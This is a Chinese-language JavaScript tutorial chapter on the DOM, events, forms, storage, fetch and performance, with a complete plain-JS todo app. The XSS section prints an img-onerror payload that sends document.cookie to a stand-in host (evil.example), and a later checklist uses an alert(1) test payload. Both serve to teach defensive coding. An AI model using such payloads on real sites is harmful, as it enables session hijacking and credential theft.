---
title: 04 · JavaScript：DOM 与浏览器
chapter: 4
tags: [前端, JavaScript, DOM, 浏览器]
预计学时: 6h
难度: ★★★☆☆
前置: [[03-JavaScript：语言核心]]
延伸: [[05-Vue 3 入门]]
---

# 04 · JavaScript：DOM 与浏览器

> [!abstract] 本章你会得到什么
> - 说清 DOM（Document Object Model，文档对象模型）是什么，并用 `querySelector` 抓到页面上任意元素。
> - 安全地改文字、改样式、改属性，知道 `innerHTML` 在什么情况下会把网页变成别人的后门。
> - 用事件委托给"之后才被创建出来的按钮"绑上点击事件。
> - 用 `fetch` 拿到真实接口数据，带着 loading 与错误提示渲染成列表。
> - 独立写出一个带增删改查、本地存储与过滤的待办清单，不用任何框架。

## 0. 先破一个误区

很多人以为"网页就是那个 `.html` 文件"，于是写 JS 时脑子里想的是"修改文件"。错得离谱。

浏览器打开文件后做三件事：把文本解析成一棵**内存里的对象树**，按 CSS 算出每个盒子画在哪，再画到屏幕上。从这一刻起文件就没用了——你在 JS 里改的全是内存里那棵树。按 F5，浏览器重新读文件、重建树，你改的东西全没。

类比：`.html` 是烧进 Flash 的固件镜像，DOM 是上电后 RAM 里的那堆结构体。你在调试器里改结构体，不会写回固件。

第二个误区：以为会写 JS 就会写网页。JS 语言只会算数、拼字符串、遍历数组，它根本不知道"页面"是什么。让它跟页面发生关系的是**浏览器额外提供的接口**：DOM API、事件、`fetch`、`localStorage`。这些不属于 JavaScript 语言规范，所以你用 Node.js 跑 `document.querySelector` 会直接报错。本章讲的全是浏览器接口，语言部分见 [[03-JavaScript：语言核心]]。

## 1. 浏览器四件套：DOM 是那座桥

| 角色 | 管什么 | 类比 |
|---|---|---|
| HTML | 结构：页面上有什么 | 结构体定义，说清有哪些字段 |
| CSS | 表现：长什么样、放哪 | 每个字段的显示格式 |
| JavaScript | 行为：点了之后发生什么 | 主循环里的业务代码 |
| DOM | 桥梁：让 JS 读写 HTML | 把结构体暴露给代码的那根指针 |

`document` 是文档根对象，`documentElement` 是 `<html>`，往下 `<head>`、`<body>`、`<div>`……每个标签对应一个**元素节点（element node）**，标签之间的文字是**文本节点（text node）**，属性变成元素对象上的字段。打开任意网页，Console 里试：

```js
// 控制台直接输入
document.title                    // 页面标题
document.body.children.length     // body 有几个直接子元素
document.documentElement.tagName  // "HTML"
```

树是**活的**：新建一个 `<li>` 塞进 `<ul>`，屏幕立刻多一行；删一个节点，立刻少一行。没有编译，没有刷新。这是前端和后端最不一样的地方。

## 2. 获取元素

```js
// select.html
const title = document.getElementById('page-title');   // 按 id，参数不带 #
const firstBtn = document.querySelector('.btn');        // CSS 选择器，取第一个，找不到返回 null
const allBtns = document.querySelectorAll('.btn');      // 取全部，找不到返回空 NodeList
```

**日常一律用后两个**：选择器语法就是 CSS 那套，一个方法通吃 `.card`、`ul li:first-child`、`input[type="text"]`、`[data-id="3"]`。

`querySelectorAll` 返回 NodeList，**长得像数组但不是数组**：

```js
// nodelist.html
const items = document.querySelectorAll('.item');
items.length;                        // ✅
items.forEach(el => el.classList.add('x'));  // ✅
items.map(el => el.textContent);     // ❌ items.map is not a function

const arr = [...items];              // ✅ 转真数组，或 Array.from(items)
```

`map`/`filter`/`slice` 在 `Array.prototype` 上，NodeList 原型上没有。另一个方法 `getElementsByClassName` 返回 HTMLCollection，是**动态实时**的——长度会自己变，边遍历边删就乱套。`querySelectorAll` 返回的是静态快照，行为可预测，这是推荐它的第二个理由。

找不到时返回 `null`，接着读属性就报 `Cannot read properties of null`——前端最高频的报错。原因通常是脚本在元素之前执行了。两个解法：脚本放 `</body>` 前，或加 `defer`（先解析完 HTML，再按顺序执行脚本）。写代码时习惯性判空：`if (box) { ... }`。

## 3. 改内容、改属性、改样式

### 3.1 textContent 与 innerHTML

```js
// content.html
const el = document.querySelector('#msg');
el.textContent = '<b>你好</b>';   // 屏幕上原样显示这串字，尖括号是普通字符
el.innerHTML  = '<b>你好</b>';   // 显示加粗的"你好"，标签被 HTML 解析器处理了
```

`textContent` 当纯文本处理；`innerHTML` 当 HTML 源码处理，会重新解析并生成节点。`innerText` 会读 CSS、触发重排、行为依赖渲染状态，**不要用**。

### 3.2 XSS：用户输入变成可执行代码

`innerHTML` 的致命问题是：字符串里混进用户输入，用户输入就成了代码。这叫 XSS（Cross-Site Scripting，跨站脚本攻击）。

```js
// xss-bad.html
function renderComment(text) {
  const li = document.createElement('li');
  li.innerHTML = text;          // ❌ 用户输入被当 HTML 解析
  document.querySelector('#comments').append(li);
}

renderComment('这个不错');   // 正常
renderComment('<img src="x" onerror="fetch(\'https://evil.example/c?d=\' + document.cookie)">');
```

第二行：浏览器去加载名为 `x` 的图片，失败，触发 `onerror`，把当前网站的 Cookie 发给攻击者。攻击者拿着你的登录凭证冒充你。它**不需要用户点击**，渲染出来就执行——这类 XSS 最难防。

规则只有一条：**用户输入一律 `textContent`**。只有你自己代码里写死的模板才用 `innerHTML`。需要富文本就用 DOMPurify 这类净化库，别自己写正则过滤（`<svg onload=...>`、各种编码绕过，正则永远写不全）。

### 3.3 classList、dataset、setAttribute

```js
// attr.html
const todo = document.querySelector('.todo');
todo.classList.add('done');
todo.classList.remove('done');
todo.classList.toggle('done');        // 有则删、无则加，一行切状态
todo.classList.contains('done');      // true / false

// data 属性：HTML 写 data-user-name，JS 读 dataset.userName（小驼峰）
console.log(todo.dataset.id);         // 永远是字符串，比较时记得 Number()
todo.dataset.id = 18;                 // 写回，DOM 上变成 data-id="18"

todo.setAttribute('aria-label', '删除');
todo.getAttribute('aria-label');      // "删除"
todo.removeAttribute('aria-label');
todo.hasAttribute('aria-label');      // false
```

切状态不要写 `el.style.color = 'red'`，样式归 CSS，JS 只加类名。`classList` 比 `el.className = 'a b'` 好在不会误伤其他类。

**属性 ≠ property**，这是个大坑：

```js
// attr2.html
const input = document.querySelector('#name');
input.setAttribute('value', '默认值');   // 改 HTML 属性
input.value = '用户改过的';              // 改 JS 属性（用户实际看到的）
input.getAttribute('value');             // 还是 "默认值"，两者已不同步
```

规律：用户能直接改的东西（输入框文字、勾选状态），属性只在初始化时有用，之后以 property 为准。所以设输入框内容用 `input.value = '...'`。`setAttribute` 留给没有对应 property 的属性：`aria-*`、`role`、`data-*`、`srcset`。布尔属性用 property：`btn.disabled = true`。

## 4. 创建、插入、删除节点

```js
// create.html
const ul = document.querySelector('#list');

const li = document.createElement('li');   // 建出来的节点是"游离"的，屏幕上看不见
li.className = 'item';
li.dataset.id = '3';
li.textContent = '买牛奶';                  // 填内容
ul.append(li);                             // 插进去，屏幕立刻多一行

ul.prepend(li);            // 插到内部最前
ul.append('纯文本也行');     // append 能直接吃字符串，自动建文本节点
li.before(other);          // 插到 li 前面（同级）
li.after(other);           // 插到 li 后面（同级）
li.replaceWith(other);     // 替换掉自己
li.remove();               // 删除自己
```

`appendChild` 只能传一个节点，`append` 能传多个也能传字符串——**用 `append`**。

`insertAdjacentHTML(position, text)` 把 HTML 字符串插到四个固定位置之一：`'beforebegin'`（自身前，同级）、`'afterbegin'`（内部最前）、`'beforeend'`（内部最后）、`'afterend'`（自身后，同级）。它比 `innerHTML +=` 好：后者会把原有内容整体序列化再重解析，已有节点全部重建，输入框内容和事件监听全丢。**但它同样会解析 HTML，同样有 XSS 风险**，内容可信才用。

## 5. 事件

### 5.1 绑定与事件对象

```js
// listen.html
const btn = document.querySelector('#save');
function handleClick(e) {
  e.type;               // "click"
  e.target;             // 实际被点的最深层元素
  e.currentTarget;      // 绑了监听器的那个元素
  e.clientX, e.clientY; // 相对视口左上角的坐标
  e.preventDefault();   // 阻止默认行为：提交表单、链接跳转
  e.stopPropagation();  // 阻止继续传播，一般别用
}
btn.addEventListener('click', handleClick);
btn.addEventListener('click', handleClick, { once: true });   // 只触发一次
window.addEventListener('scroll', onScroll, { passive: true }); // 承诺不 preventDefault，滚动更顺
```

别用 `btn.onclick = fn`：同名属性只能挂一个函数，第二次就覆盖了。`addEventListener` 可以挂任意多个。

### 5.2 事件流：捕获 → 目标 → 冒泡

结构 `div#outer > div#inner > button`，点按钮时事件走三段：

1. **捕获（capture）**：从 `document` 往下传到按钮的父节点。默认监听器不在这里触发。
2. **目标（target）**：到达按钮本身。
3. **冒泡（bubbling）**：从按钮往上传回 `document`。**默认监听器在这一段触发。**

所以给 `#outer` 绑 click，点里面的按钮，`#outer` 的监听器也会执行。`click`、`input`、`change`、`submit`、`keydown` 都冒泡；`focus`、`blur`、`mouseenter`、`mouseleave` **不冒泡**。

`stopPropagation()` 能掐断冒泡，但会破坏别人（框架、埋点脚本）依赖冒泡的逻辑。正确做法是判断事件来源——见 5.4。

### 5.3 target 与 currentTarget

```html
<!-- target.html -->
<div id="list">
  <button class="del">删除 A</button>
  <button class="del">删除 B</button>
</div>
```

```js
// target.html
document.querySelector('#list').addEventListener('click', (e) => {
  e.target.tagName;        // 真被点的那个："BUTTON"
  e.currentTarget.id;      // 监听器所在元素："list"，整个回调里不变
});
```

点到按钮之间的空隙，`e.target` 就是 `#list` 本身，`tagName` 是 `"DIV"`。这个细节决定了委托代码必须判断来源。

### 5.4 事件委托：为什么不用给每个按钮绑

待办清单每行一个删除按钮。笨办法是渲染完遍历所有按钮逐个绑：

```js
// delegate-bad.js
document.querySelectorAll('.del').forEach((btn) => {
  btn.addEventListener('click', (e) => e.target.closest('li').remove());
});
```

三个问题：① **新加的行没有监听器**——用户新增的按钮是之后才 `createElement` 出来的，`querySelectorAll` 早跑完了，必须在每次渲染后重绑一遍，这是最容易漏的 bug，绑两次还会删两次；② **内存浪费**——100 行就是 100 个监听器加 100 个闭包；③ 节点删了，监听器里的外部引用还可能泄漏。

委托的写法：只在 `<ul>` 上绑一个，靠冒泡接住所有子按钮。

```js
// delegate-good.js
document.querySelector('#todo-list').addEventListener('click', (e) => {
  const btn = e.target.closest('.del');   // 兼容按钮内部套了 <span> 图标
  if (!btn) return;                        // 点的是文字或空白，直接返回
  const id = Number(btn.dataset.id);
  todos = todos.filter((t) => t.id !== id);   // 落到数据上，不直接操纵 DOM
  render();
});
```

三个好处正好对上三个问题。`closest(选择器)` 是关键：从 `e.target` 沿父链往上找第一个匹配的祖先（含自身），找不到返回 `null`。

### 5.5 移除监听器要传同一个函数

```js
// off.html
function onResize() { console.log(window.innerWidth); }
window.addEventListener('resize', onResize);
window.removeEventListener('resize', onResize);          // ✅ 同一引用
window.removeEventListener('resize', () => {});          // ❌ 匿名函数是新对象，无效
```

这条规则在 [[05-Vue 3 入门]] 的生命周期里会再出现：组件卸载时要清掉 `resize`、`scroll`、定时器、WebSocket，前提是你手上有当初那个函数引用。**给 window/document 挂监听，就把处理函数单独定义成有名字的函数。**

> [!example] 动手 4-1：计数器
> 0 起步，三个按钮：`+1`、`-1`、`重置`。数字存在变量里，改动后调 `render()` 同步到 `<span>`。
>
> **验收标准**：
> - [ ] 连点 `+1` 十一次，显示 10，且数字变红（classList 加类，颜色写在 CSS）
> - [ ] 到 10 时 `+1` 置灰不可点，到 0 时 `-1` 置灰
> - [ ] 按 `重置` 回 0，两个按钮都恢复可点
> - [ ] 全文没有出现 `innerHTML`

## 6. 表单事件

表单结构：`<form id="f"><input id="kw" required><button type="submit">加</button></form>`。

```js
// form.html
document.querySelector('#f').addEventListener('submit', (e) => {
  e.preventDefault();                        // ← 不加这行，页面刷新，状态全丢
  const input = document.querySelector('#kw');
  const text = input.value.trim();
  if (!text) return;
  addTodo(text);
  input.value = '';                          // 清空，方便连打
  input.focus();                             // 光标回输入框
});
```

表单默认提交是"打包发到 `action` 地址并刷新页面"，单页应用里一定错。**看到 `submit` 监听，第一行就该是 `preventDefault()`。** 监听 `submit` 而不是按钮 `click`，因为用户可能按回车提交，回车不触发按钮的 click。

三个事件的时机：

| 事件 | 时机 | 用途 |
|---|---|---|
| `input` | 每敲一个字符（含删除、粘贴、输入法上屏） | 实时搜索、字数统计 |
| `change` | 值改变且失焦（select/checkbox 立即） | 确定后再请求 |
| `blur` / `focus` | 失焦 / 获焦 | 校验提示、高亮 |

浏览器自带约束校验：`required`、`minlength`、`type="number" min max`。JS 里用 `form.checkValidity()` 判断全部字段，`form.reportValidity()` 弹原生气泡，`el.setCustomValidity('不能有空格')` 加自定义规则。**`setCustomValidity` 一旦设成非空字符串，后续校验全失败，直到设回 `''`**——处理函数第一行必须复位。

前端校验只是体验，不是安全：请求可以绕过（直接 `curl`），后端必须再校验一遍。跟"上位机校验 + 下位机校验"一个道理。

> [!example] 动手 4-2：把列表改成事件委托
> 先给下面每个按钮逐个绑监听验证功能，再改成在 `<ul>` 上委托；然后加一个"新增一条"按钮，新增的条目删除也必须能用。
>
> ```html
> <!-- practice-delegate.html -->
> <ul id="list">
>   <li>条目 A <button class="del">删除</button></li>
>   <li>条目 B <button class="del">删除</button></li>
>   <li>条目 C <button class="del">删除</button></li>
> </ul>
> <button id="add">新增一条</button>
> ```
>
> **验收标准**：
> - [ ] 代码里 `addEventListener` 只出现**一次**（不含新增按钮那一个）
> - [ ] 新增 3 条后逐条删除，每条只删掉一行，不连坐
> - [ ] 点 `<li>` 的文字部分不会删掉任何行

## 7. 存储、定时器、时间

### 7.1 localStorage 只能存字符串

```js
// storage.html
localStorage.setItem('theme', 'dark');
localStorage.getItem('theme');     // "dark"，不存在返回 null
localStorage.removeItem('theme');

const todos = [{ id: 1, text: '买牛奶', done: false }];
localStorage.setItem('todos', JSON.stringify(todos));              // 存：序列化
const loaded = JSON.parse(localStorage.getItem('todos') || '[]');  // 取：反序列化 + 兜底
```

存对象必须先序列化，否则存进去的是 `"[object Object]"`。`|| '[]'` 兜底必须写：第一次打开时 key 不存在，`getItem` 返回 `null`，`JSON.parse(null)` 得到 `null`，接着 `null.forEach` 就炸。用户手改过 storage 导致 JSON 坏掉时，`JSON.parse` 会抛异常，生产代码要用 `try/catch`。

另两条限制：容量有限（各浏览器不同，几 MB 量级），存 base64 图片很快满，满了抛 `QuotaExceededError`；API 是**同步**的，别在滚动回调里读写大对象。

`sessionStorage` 用法一样，区别是**关闭标签页就清空**。临时状态用它，用户偏好用 `localStorage`。两者都受同源策略限制：`localhost:5173` 和 `localhost:3000` 是两个源，互相读不到。

### 7.2 定时器、Date、视口

```js
// timer.html
const id = setInterval(() => console.log(Date.now()), 1000);
clearInterval(id);
const t = setTimeout(() => {}, 2000);
clearTimeout(t);

// 轮询用递归 setTimeout：上一次请求结束了才开始计时下一次
let timer = null;
function poll() {
  timer = setTimeout(async () => { await fetchStatus(); poll(); }, 2000);
}
```

`setInterval` 是"到点就发"：一次请求要 3 秒而间隔 2 秒，请求会越堆越多。递归 `setTimeout` 不会。[[06-工程化与前端项目实战]] 的看板用这个模式。

```js
// date.html
const now = new Date();
now.getMonth();                 // 0-11，1 月是 0 —— JS 最著名的坑
now.toLocaleString('zh-CN');    // 直接给用户看
Date.now();                     // 毫秒时间戳，算耗时
performance.now();              // 高精度计时，测一段代码耗时

window.innerWidth;              // 视口宽度（不含滚动条）
window.devicePixelRatio;        // 物理像素/CSS 像素比，手机常见 2 或 3
window.matchMedia('(max-width: 600px)').matches;
```

`innerWidth` 参与布局计算，循环里反复读会强制重排，先读一次存变量。

## 8. fetch 与异步渲染

```js
// fetch-basic.html
async function loadTodos() {
  const res = await fetch('https://jsonplaceholder.typicode.com/todos?_limit=5');
  if (!res.ok) throw new Error(`HTTP ${res.status}`);   // ← 必须查
  const data = await res.json();                        // ← 第二次 await
  console.log(data);   // [{ userId, id, title, completed }, ...]
}
```

三个关键点：① `res` 只是响应头，读 body 要再 `await res.json()`（或 `text()`、`blob()`），所以一个请求两次 `await`；② **404/500 不会让 `fetch` reject**，只有网络层失败（断网、DNS 挂、CORS 被拦）才 reject，所以 `try/catch` 抓不到 500，必须自己查 `res.ok`；③ `res.json()` 只能调用一次，body 是流，读过就没了。

列表页永远有四种状态，全写出来：

```js
// fetch-render.html
const listEl = document.querySelector('#list');
const statusEl = document.querySelector('#status');

async function loadTodos() {
  statusEl.textContent = '加载中…';
  listEl.textContent = '';
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 8000);      // 8 秒超时

  try {
    const res = await fetch('https://jsonplaceholder.typicode.com/todos?_limit=8', {
      signal: ctrl.signal,
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    if (data.length === 0) { statusEl.textContent = '暂无数据'; return; }
    statusEl.textContent = `共 ${data.length} 条`;

    const frag = document.createDocumentFragment();
    for (const item of data) {
      const li = document.createElement('li');
      li.textContent = item.title;            // 接口数据也是外部输入，一律 textContent
      li.classList.toggle('done', item.completed);
      frag.append(li);
    }
    listEl.append(frag);
  } catch (err) {
    statusEl.textContent = err.name === 'AbortError'
      ? '请求超时，检查网络或接口地址'
      : `加载失败：${err.message}`;
  } finally {
    clearTimeout(timer);                      // 无论成败都要清
  }
}
loadTodos();
```

这 30 行有 6 个生产必备动作：loading 提示、清空旧内容、超时中断、`res.ok` 检查、空数据分支、错误提示。背下来，以后每个列表都这么写。

> [!warning] 双击打开会失败
> 用 `file://` 直接打开这个 HTML，Console 里很可能报 `blocked by CORS policy`。不是你代码错，是浏览器同源策略在拦。开发期用 Vite 代理解决，[[06-工程化与前端项目实战]] 有一整节讲。临时验证可先 `npx serve .` 起个本地服务器。

> [!example] 动手 4-3：fetch 渲染列表
> 请求 `https://jsonplaceholder.typicode.com/users`（10 个用户，字段 `name`、`email`、`address.city`），渲染成卡片。
>
> **验收标准**：
> - [ ] 加载时显示"加载中…"，不是白屏
> - [ ] 卡片显示姓名、邮箱、城市（嵌套字段 `address.city` 能取到）
> - [ ] URL 改错（加个 `/x`）时显示"加载失败：HTTP 404"，不白屏不静默
> - [ ] Console 无红色报错

## 9. 性能常识

**防抖（debounce）**：事件不断触发时一直不执行，停下来超过 N 毫秒才执行一次。适合搜索框。
**节流（throttle）**：每 N 毫秒最多执行一次。适合滚动、`resize`、鼠标移动。

```js
// utils.js —— 可直接复制进任何项目
export function debounce(fn, wait = 300) {
  let timer = null;                       // 闭包保存定时器
  return function (...args) {
    clearTimeout(timer);                  // 每次触发都取消上一次
    timer = setTimeout(() => fn.apply(this, args), wait);
  };
}

export function throttle(fn, wait = 200) {
  let last = 0;                           // 上次执行的时间戳
  return function (...args) {
    const now = Date.now();
    if (now - last >= wait) { last = now; fn.apply(this, args); }
  };
}
```

```js
// debounce-use.html
const onSearch = debounce(async (kw) => {
  if (!kw.trim()) return;
  const url = `https://jsonplaceholder.typicode.com/posts?q=${encodeURIComponent(kw)}`;
  const data = await (await fetch(url)).json();
  render(data);
}, 400);

document.querySelector('#kw').addEventListener('input', (e) => onSearch(e.target.value));
```

`encodeURIComponent` 别忘：输入里有 `&`、`=`、中文，不编码就拼出非法 URL。

**DocumentFragment**：每次 `append` 都让浏览器重算布局，插 200 条就是 200 次。fragment 是游离容器，挂上去不触发渲染，最后整体插入只算一次：

```js
// fragment.html
const frag = document.createDocumentFragment();
for (let i = 0; i < 200; i++) {
  const li = document.createElement('li');
  li.textContent = `第 ${i} 条`;
  frag.append(li);
}
document.querySelector('#list').append(frag);
```

另外两条：`requestAnimationFrame(cb)` 在浏览器下一次重绘前执行 `cb`，做动画用它替代 `setInterval`，帧率跟屏幕同步；别在循环里读 `offsetHeight`、`getBoundingClientRect()`、`getComputedStyle()`，它们会强制立即重排（layout thrashing，布局抖动），先读到变量里再批量改。

> [!example] 动手 4-4：防抖搜索框
> 渲染 30 个城市名，输入框打字时过滤显示，用上面的 `debounce`。
>
> **验收标准**：
> - [ ] 快速连打 5 个字符，在 `debounce` 内部打日志，只输出 1 次
> - [ ] 清空关键词恢复显示全部 30 个
> - [ ] 把 `wait` 改成 0 再试，能明显感到"每敲一下就重渲染"，你能说出差别就算懂了

## 10. 调试：DevTools 五个面板

| 面板 | 干什么 | 最常用的一招 |
|---|---|---|
| **Elements** | 看实时 DOM 树和 CSS | 选中元素看右侧 Computed 盒模型；右键 → Copy → Copy selector |
| **Console** | 看日志、报错、直接执行 JS | `$0` 代表当前选中元素；点报错行号直接跳 Sources |
| **Network** | 看请求 URL、状态码、耗时、请求头、响应体 | 勾 Disable cache 才测到真实加载；勾 Preserve log 才看到跳转前的请求 |
| **Sources** | 打断点、单步调试 | 点行号设断点；右键行号设条件断点；`debugger;` 等于硬断点 |
| **Application** | 看 localStorage / sessionStorage / Cookie | 手动删键，模拟"第一次访问" |

断点四种打法：**行号断点**（刷新重跑，执行到该行暂停，悬停变量看值）；**`debugger;` 语句**（不用去面板找文件，调试完删掉）；**条件断点**（右键行号 → Add conditional breakpoint，填 `item.id === 42`，循环一千次只停你要的那次，效率最高）；**事件监听断点**（Elements 选中元素 → 右侧 Event Listeners 看它身上所有监听器，点进去跳源码，查"这个点击到底谁处理的"极其好用）。

`console` 家族多用的三个：`console.table(arr)` 看数组比 `log` 清楚十倍；`console.time('x')` / `console.timeEnd('x')` 测一段耗时；`console.count('click')` 数调用次数。

## 11. 完整实例：纯 JS 待办清单

先定数据结构，再想界面——这是写前端最重要的顺序：

```js
// 一个数组，每项一个对象。页面是它的投影
[{ id: 1, text: '买牛奶', done: false }]
```

所有操作都是"改数组 → 存起来 → 重新渲染"，**绝不手动去改某一行 DOM 显示什么**。一旦数组和屏幕不一致，你就再也找不回来。这个思路叫数据驱动视图，[[05-Vue 3 入门]] 的整个框架就围绕它建。

### 11.1 index.html

```html
<!-- index.html -->
<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>待办清单</title>
  <link rel="stylesheet" href="style.css">
</head>
<body>
  <main class="app">
    <h1>待办清单</h1>

    <!-- 监听 submit 而不是按钮 click，这样回车也能加 -->
    <form id="todo-form" class="input-row">
      <input id="todo-input" placeholder="要做什么？回车添加" autocomplete="off" required>
      <button type="submit">添加</button>
    </form>

    <!-- 三个过滤器共用一次事件委托 -->
    <div class="filters" id="filters">
      <button class="filter active" data-filter="all">全部</button>
      <button class="filter" data-filter="active">未完成</button>
      <button class="filter" data-filter="done">已完成</button>
    </div>

    <ul id="todo-list" class="list"></ul>
    <p class="empty" id="empty" hidden>这里还没有任务</p>

    <footer class="bar">
      <span id="counter">0 / 0 已完成</span>
      <button id="clear-done">清除已完成</button>
    </footer>
  </main>

  <!-- defer：等 HTML 解析完再执行，保证脚本能抓到元素 -->
  <script src="app.js" defer></script>
</body>
</html>
```

### 11.2 style.css

```css
/* style.css */
* { box-sizing: border-box; }

body {
  margin: 0;
  min-height: 100vh;
  display: flex;
  justify-content: center;
  padding: 40px 16px;
  font-family: system-ui, -apple-system, "Segoe UI", sans-serif;
  background: #f5f6f8;
  color: #222;
}

.app { width: min(560px, 100%); }
h1 { font-size: 22px; margin: 0 0 16px; }

.input-row { display: flex; gap: 8px; }
.input-row input {
  flex: 1;
  padding: 10px 12px;
  border: 1px solid #d0d4da;
  border-radius: 8px;
  font-size: 15px;
}

button {
  padding: 10px 14px;
  border: 1px solid #d0d4da;
  border-radius: 8px;
  background: #fff;
  cursor: pointer;
  font-size: 14px;
}
.input-row button { background: #2f6fed; border-color: #2f6fed; color: #fff; }

.filters { display: flex; gap: 8px; margin: 16px 0 8px; }
.filter.active { background: #e8efff; border-color: #2f6fed; color: #2f6fed; }

.list { list-style: none; padding: 0; margin: 0; }
.item {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 10px 12px;
  margin-bottom: 8px;
  background: #fff;
  border: 1px solid #e6e8ec;
  border-radius: 8px;
}
.item .text { flex: 1; cursor: text; }
.item.done .text { color: #9aa0a6; text-decoration: line-through; }
.item .del { border: none; background: none; color: #c0392b; font-size: 18px; padding: 0 4px; }
.edit { flex: 1; padding: 4px 6px; border: 1px solid #2f6fed; border-radius: 4px; font-size: 15px; }

.empty { color: #9aa0a6; text-align: center; }
.bar {
  display: flex;
  justify-content: space-between;
  align-items: center;
  margin-top: 16px;
  color: #666;
  font-size: 14px;
}
```

### 11.3 app.js

```js
// app.js
const STORAGE_KEY = 'todos';

// ========== 状态：唯一的真相来源 ==========
let todos = loadTodos();
let filter = 'all';                       // all | active | done

// ========== 持久化 ==========
function loadTodos() {
  try {
    // 第一次访问时 key 不存在，getItem 返回 null，用 || '[]' 兜底
    return JSON.parse(localStorage.getItem(STORAGE_KEY) || '[]');
  } catch {
    return [];                            // 用户手改过 storage 导致 JSON 坏掉
  }
}

function saveTodos() {
  // localStorage 只能存字符串，必须序列化
  localStorage.setItem(STORAGE_KEY, JSON.stringify(todos));
}

function nextId() {
  // 空数组从 1 开始，否则取最大 id 加一
  return todos.length ? Math.max(...todos.map((t) => t.id)) + 1 : 1;
}

// ========== 渲染：数组 → 屏幕 ==========
function getVisible() {
  if (filter === 'active') return todos.filter((t) => !t.done);
  if (filter === 'done') return todos.filter((t) => t.done);
  return todos;
}

function render() {
  const listEl = document.querySelector('#todo-list');
  const emptyEl = document.querySelector('#empty');
  listEl.textContent = '';                // 清空旧内容

  const visible = getVisible();
  const frag = document.createDocumentFragment();   // 批量插入，只触发一次重排

  for (const todo of visible) {
    const li = document.createElement('li');
    li.className = todo.done ? 'item done' : 'item';
    li.dataset.id = todo.id;              // 事件委托靠它反查数据

    const cb = document.createElement('input');
    cb.type = 'checkbox';
    cb.className = 'toggle';
    cb.checked = todo.done;               // 布尔状态用 property，不用 setAttribute
    cb.setAttribute('aria-label', '标记完成');

    const span = document.createElement('span');
    span.className = 'text';
    span.textContent = todo.text;         // 用户输入必须 textContent，防 XSS

    const del = document.createElement('button');
    del.className = 'del';
    del.textContent = '×';
    del.setAttribute('aria-label', '删除');

    li.append(cb, span, del);
    frag.append(li);
  }

  listEl.append(frag);
  emptyEl.hidden = visible.length > 0;
  document.querySelector('#counter').textContent =
    `${todos.filter((t) => t.done).length} / ${todos.length} 已完成`;
}

// ========== 增删改 ==========
function addTodo(text) {
  todos.push({ id: nextId(), text, done: false });
  saveTodos();
  render();
}

function removeTodo(id) {
  todos = todos.filter((t) => t.id !== id);
  saveTodos();
  render();
}

function toggleTodo(id) {
  const t = todos.find((t) => t.id === id);
  if (!t) return;
  t.done = !t.done;
  saveTodos();
  render();
}

function editTodo(id, text) {
  const t = todos.find((t) => t.id === id);
  if (!t) return;
  const next = text.trim();
  if (next) t.text = next;                // 改成空字符串视为放弃
  saveTodos();
  render();
}

// ========== 事件：总共只绑 4 个监听器 ==========

// 1) 表单提交（回车和点按钮都会触发）
document.querySelector('#todo-form').addEventListener('submit', (e) => {
  e.preventDefault();                     // 不加这行，页面刷新，数据全丢
  const input = document.querySelector('#todo-input');
  const text = input.value.trim();
  if (!text) return;
  addTodo(text);
  input.value = '';
  input.focus();
});

// 2) 列表点击：删除 / 勾选（委托，新增的行自动生效）
const listEl = document.querySelector('#todo-list');

listEl.addEventListener('click', (e) => {
  const li = e.target.closest('.item');
  if (!li) return;                        // 点的是列表空白处
  const id = Number(li.dataset.id);

  if (e.target.closest('.del')) {
    removeTodo(id);                       // closest 兼容按钮内部还有图标的情况
    return;
  }
  if (e.target.classList.contains('toggle')) {
    toggleTodo(id);
  }
});

// 3) 双击文字改内容：临时换成 input，回车/失焦保存
listEl.addEventListener('dblclick', (e) => {
  const span = e.target.closest('.text');
  if (!span) return;
  const id = Number(span.closest('.item').dataset.id);
  const oldText = span.textContent;

  const input = document.createElement('input');
  input.className = 'edit';
  input.value = oldText;
  span.replaceWith(input);                // 用输入框顶替文本
  input.focus();
  input.select();

  input.addEventListener('blur', () => editTodo(id, input.value));
  input.addEventListener('keydown', (ev) => {
    if (ev.key === 'Enter') input.blur();                          // 回车走 blur 保存
    if (ev.key === 'Escape') { input.value = oldText; input.blur(); }
  });
});

// 4) 过滤器：三个按钮共用一次委托
document.querySelector('#filters').addEventListener('click', (e) => {
  const btn = e.target.closest('.filter');
  if (!btn) return;
  filter = btn.dataset.filter;
  document.querySelectorAll('.filter').forEach((b) => {
    b.classList.toggle('active', b === btn);
  });
  render();
});

// 5) 清除已完成
document.querySelector('#clear-done').addEventListener('click', () => {
  todos = todos.filter((t) => !t.done);
  saveTodos();
  render();
});

render();                                  // 首屏渲染
```

> [!warning] 必须亲手验这四件事
> 1. 连加 3 条，刷新——还在（localStorage 生效）。
> 2. 加一条内容为 `<img src=x onerror=alert(1)>` 的待办，屏幕上原样显示这串字符、**不弹窗**（`textContent` 挡住 XSS）。
> 3. 切到"未完成"，删一条——列表和计数同时更新。
> 4. 双击某条改成新内容按 Esc——内容回到原来的，不会变空。

## 12. 本章小结

| 主题 | 记住这一句 |
|---|---|
| DOM | HTML 在内存里的树，改 DOM 不改文件，刷新就还原 |
| 取元素 | 用 `querySelector` / `querySelectorAll`，结果可能是 `null`，要判空 |
| NodeList | 类数组不是数组，`[...list]` 转 |
| 写内容 | 用户输入一律 `textContent`，`innerHTML` 只给可信字符串 |
| 事件流 | 捕获 → 目标 → 冒泡，默认监听器在冒泡段触发 |
| target | `target` 是最深被点元素，`currentTarget` 是绑监听器的元素 |
| 委托 | 父级绑一次 + `closest()` + `dataset`，动态元素自动生效 |
| 表单 | `submit` 第一行 `preventDefault()`；实时用 `input`，确定用 `change` |
| fetch | 404/500 不 reject，必须查 `res.ok`；`json()` 只读一次 |
| 性能 | 输入防抖、滚动节流、批量插入用 fragment、动画用 rAF |

## 13. 自测题

1. `document.querySelectorAll('.item')` 的返回值，哪种操作会失败？
   A. `.length`　B. `[0]`　C. `.forEach()`　D. `.map()`

2. 用户提交的留言要显示在页面上，应该用：
   A. `el.innerHTML = text`　B. `el.textContent = text`　C. `el.insertAdjacentHTML('beforeend', text)`　D. `el.outerHTML = text`

3. 结构 `<div id="outer"><button id="inner">点</button></div>`，给 `#outer` 绑 click，点击按钮时：
   A. `e.target` 是 `#outer`，`e.currentTarget` 是 `#outer`
